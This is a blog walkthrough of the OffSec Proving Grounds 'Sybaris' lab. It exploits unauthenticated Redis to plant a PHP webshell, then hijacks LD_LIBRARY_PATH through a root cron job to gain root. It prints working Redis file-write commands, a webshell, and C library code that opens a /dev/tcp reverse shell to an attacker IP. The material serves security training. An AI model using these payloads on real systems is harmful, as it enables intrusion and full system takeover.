---
layout: post
title: "Offsec Proving Grounds - Sybaris Walkthrough"
subtitle: "Medium Difficulty"
date: 2025-12-09
author: "May Azcarraga"
categories: [security, penetration-testing]
tags: [offsec, redis, htmly, ld-library-path, privilege-escalation, linux, cron]
img: ":2025-12-09-sybaris/Pasted-image-20251208215550.png"
image_viewer_on: true
image_lazy_loader_on: true
---

## Overview

**Challenge/Lab:** Offsec Proving Grounds - Sybaris  
**Platform:** OffSec Labs  
**Difficulty:** Medium  
**Status:** ✅ Complete

### Summary

In this walkthrough, we exploit an exposed Redis instance to write a PHP webshell to the web server. After gaining initial access, we escalate privileges by exploiting a cron job that uses LD_LIBRARY_PATH, allowing us to inject a malicious shared library that executes as root.

**OS:** Linux (CentOS)

---

## Reconnaissance & Enumeration

### Initial Scan

We begin with a full port scan using `rustscan`:

```bash
rustscan -a $ip -r 1-65535 --ulimit 5000 -- -A -sC -sV
```

**Results:**

```
PORT     STATE SERVICE REASON         VERSION
21/tcp   open  ftp     syn-ack ttl 61 vsftpd 3.0.2
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_drwxrwxrwx    2 0        0               6 Apr 01  2020 pub [NSE: writeable]
| ftp-syst: 
|   STAT: 
| FTP server status:
|      Connected to 192.168.45.245
|      Logged in as ftp
|      TYPE: ASCII
|      vsFTPd 3.0.2 - secure, fast, stable
|_End of status
22/tcp   open  ssh     syn-ack ttl 61 OpenSSH 7.4 (protocol 2.0)
80/tcp   open  http    syn-ack ttl 61 Apache httpd 2.4.6 ((CentOS) PHP/7.3.22)
|_http-server-header: Apache/2.4.6 (CentOS) PHP/7.3.22
|_http-title: Sybaris - Just another HTMLy blog
|_http-generator: HTMLy v2.7.5
| http-robots.txt: 11 disallowed entries 
| /config/ /system/ /themes/ /vendor/ /cache/ 
| /changelog.txt /composer.json /composer.lock /composer.phar /search/ 
|_/admin/
6379/tcp open  redis   syn-ack ttl 61 Redis key-value store 5.0.9
```

**Findings:**
- Port 21 (FTP) - vsftpd 3.0.2 with anonymous login enabled
- Port 22 (SSH) - OpenSSH 7.4
- Port 80 (HTTP) - Apache 2.4.6 running HTMLy v2.7.5
- Port 6379 (Redis) - Redis 5.0.9 (unauthenticated)

### Web Service Enumeration

Visiting the website on port 80:

![:sybaris-home](:2025-12-09-sybaris/Pasted-image-20251208215550.png)

The site is running HTMLy v2.7.5, a flat-file CMS/blog platform.

![:htmly-blog](:2025-12-09-sybaris/Pasted-image-20251208215929.png)

Checking `robots.txt`:

![:robots-txt](:2025-12-09-sybaris/Pasted-image-20251208220020.png)

Examining the sitemap:

![:sitemap](:2025-12-09-sybaris/Pasted-image-20251208220144.png)

![:sitemap-details](:2025-12-09-sybaris/Pasted-image-20251208221224.png)

![:jquery-version](:2025-12-09-sybaris/Pasted-image-20251208221428.png)

The site uses jQuery v1.11.3.

### Redis Enumeration

Testing the Redis instance on port 6379:

![:redis-test](:2025-12-09-sybaris/Pasted-image-20251208215947.png)

```bash
redis-cli -h 192.168.232.93
192.168.232.93:6379> ping
PONG
```

The Redis instance is accessible without authentication!

---

## Vulnerability Analysis

### Vulnerability Identified

**Type:** Unauthenticated Redis Access + LD_LIBRARY_PATH Privilege Escalation  
**Severity:** Critical

The Redis instance allows unauthenticated access, which can be exploited to write files to the web server. Additionally, a cron job with LD_LIBRARY_PATH misconfiguration provides a privilege escalation path.

---

## Exploitation

### Tools Used

| Tool | Purpose |
|------|---------|
| rustscan | Port scanning |
| redis-cli | Redis interaction |
| PHP webshell | Remote code execution |
| linpeas | Linux privilege escalation enumeration |
| gcc | Compiling malicious library |

### Step 1: Exploiting Redis to Write Webshell

Using Redis, we can write a PHP webshell to the web server:

![:redis-webshell](:2025-12-09-sybaris/Pasted-image-20251208220414.png)

![:redis-config](:2025-12-09-sybaris/Pasted-image-20251208220431.png)

![:webshell-access](:2025-12-09-sybaris/Pasted-image-20251208230243.png)

Connect to Redis and configure it to write to the web directory:

```bash
redis-cli -h 192.168.232.93
config set dir /var/www/html
config set dbfilename shell.php
set test "<?php system($_GET['cmd']); ?>"
save
```

Now we can execute commands via the webshell:

```
http://192.168.232.93/shell.php?cmd=whoami
```

![:rce-confirmed](:2025-12-09-sybaris/Pasted-image-20251209201642.png)

![:command-execution](:2025-12-09-sybaris/Pasted-image-20251209000713.png)

Alternatively, we can use a different approach:

![:alternative-method](:2025-12-09-sybaris/Pasted-image-20251209202452.png)

![:webshell-working](:2025-12-09-sybaris/Pasted-image-20251209203025.png)

### Step 2: Obtaining a Reverse Shell

Use the webshell to execute a reverse shell payload and gain interactive access.

---

## Post-Exploitation

### Access Achieved

**User:** apache → root  
**Privilege Level:** User → Root (via LD_LIBRARY_PATH exploitation)

### Privilege Escalation

#### Enumerating Cron Jobs

Running linpeas reveals an interesting cron job:

![:linpeas-cron](:2025-12-09-sybaris/Pasted-image-20251209203251.png)

```
*  *  *  *  * root       /usr/bin/log-sweeper
```

A cron job runs `/usr/bin/log-sweeper` as root every minute!

#### Exploiting LD_LIBRARY_PATH

The vulnerability occurs when a SUID binary or cron job uses `LD_LIBRARY_PATH` environment variable, allowing us to control where libraries are loaded from.

**Step 1:** Create a malicious shared library:

```c
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
    unsetenv("LD_LIBRARY_PATH");
    setresuid(0,0,0);
    system("/bin/bash -i >& /dev/tcp/192.168.45.245/6379 0>&1");
}
```

![:malicious-library](:2025-12-09-sybaris/Pasted-image-20251209211723.png)

**Step 2:** Compile the library:

```bash
gcc -shared -o libhijack.so -fPIC hijack.c
```

![:compile-library](:2025-12-09-sybaris/Pasted-image-20251209212142.png)

**Step 3:** Place the library in a location where the cron job will load it:

![:library-placement](:2025-12-09-sybaris/Pasted-image-20251209212301.png)

**Step 4:** Wait for the cron job to execute. Set up a listener:

```bash
nc -lvp 6379
```

![:root-shell](:2025-12-09-sybaris/Pasted-image-20251209212741.png)

![:root-access](:2025-12-09-sybaris/Pasted-image-20251209212825.png)

**Success!** We receive a root shell when the cron job executes!

Alternatively, we can use port 80 for the reverse shell:

![:alternative-port](:2025-12-09-sybaris/Pasted-image-20251209213743.png)

![:root-shell-80](:2025-12-09-sybaris/Pasted-image-20251209213626.png)

![:proof-flag](:2025-12-09-sybaris/Pasted-image-20251209214313.png)

---

## Key Findings & Lessons Learned

### What Worked Well
- **Unauthenticated Redis** provided an easy entry point for file writing
- **Redis file write capability** allowed webshell deployment
- **Cron job enumeration** revealed the privilege escalation path
- **LD_LIBRARY_PATH exploitation** was straightforward once identified

### Challenges Encountered
- **Challenge:** Finding a privilege escalation path from the apache user
- **Resolution:** Linpeas revealed the cron job with LD_LIBRARY_PATH vulnerability

- **Challenge:** Understanding how to exploit LD_LIBRARY_PATH
- **Resolution:** Created a constructor function in a shared library to execute code when loaded

### Key Takeaways
- Unauthenticated Redis instances are critical vulnerabilities
- Redis can be used to write files to arbitrary locations on the filesystem
- LD_LIBRARY_PATH in privileged scripts/binaries is a serious security risk
- Cron jobs running as root should be carefully audited
- Constructor functions in shared libraries execute automatically when loaded
- Always enumerate scheduled tasks and cron jobs during privilege escalation

### Security Recommendations
1. **Secure Redis:** Always require authentication for Redis instances
2. **Bind Redis:** Bind Redis to localhost only, not 0.0.0.0
3. **Disable Redis Commands:** Disable dangerous commands like CONFIG, SAVE, FLUSHALL
4. **Avoid LD_LIBRARY_PATH:** Never use LD_LIBRARY_PATH in privileged scripts
5. **Cron Job Security:** Audit all cron jobs running as root
6. **File Permissions:** Ensure cron job scripts and their dependencies are not writable by unprivileged users
7. **Principle of Least Privilege:** Run services with minimal required permissions

---

## References

- [HackTricks - Redis Security](https://book.hacktricks.xyz/network-services-pentesting/6379-pentesting-redis)
- [Redis Security Best Practices](https://redis.io/docs/management/security/)
- [HackTricks - LD_LIBRARY_PATH Privilege Escalation](https://book.hacktricks.xyz/linux-hardening/privilege-escalation#ld_library_path)

---

**Status:** ✅ Complete  
**Last Updated:** 2025-12-09
